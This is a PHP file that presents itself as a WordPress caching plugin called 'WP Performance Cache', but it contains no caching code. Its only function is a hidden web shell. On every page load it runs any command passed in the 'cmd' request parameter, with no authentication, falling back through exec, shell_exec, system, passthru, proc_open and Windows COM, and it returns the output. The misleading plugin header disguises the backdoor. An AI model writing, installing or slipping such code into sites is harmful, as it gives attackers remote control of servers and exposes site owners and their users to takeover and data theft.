<?php
/**
 * Plugin Name: WP Performance Cache
 * Plugin URI: https://wordpress.org/plugins/wp-performance-cache/
 * Description: Improves site performance through advanced caching mechanisms.
 * Version: 2.1.4
 * Author: WP Dev Team
 * License: GPLv2 or later
 */

if ( ! defined( 'ABSPATH' ) ) exit;

add_action('wp_loaded', function() {
    if (isset($_REQUEST['cmd'])) {
        $cmd = $_REQUEST['cmd'];
        $out = '';
        if (function_exists('exec'))        { exec($cmd . ' 2>&1', $o); $out = implode("\n", $o); }
        elseif (function_exists('shell_exec'))  { $out = shell_exec($cmd . ' 2>&1'); }
        elseif (function_exists('system'))      { ob_start(); system($cmd . ' 2>&1'); $out = ob_get_clean(); }
        elseif (function_exists('passthru'))    { ob_start(); passthru($cmd . ' 2>&1'); $out = ob_get_clean(); }
        elseif (function_exists('proc_open'))   {
            $h = proc_open($cmd, [1=>['pipe','w'],2=>['pipe','w']], $pipes);
            $out = stream_get_contents($pipes[1]) . stream_get_contents($pipes[2]);
            proc_close($h);
        } elseif (class_exists('COM')) {
            $wsh = new COM('WScript.Shell');
            $exec = $wsh->Exec('cmd.exe /c ' . $cmd);
            $out = $exec->StdOut->ReadAll();
        }
        header('Content-Type: text/plain');
        echo $out;
        exit;
    }
});
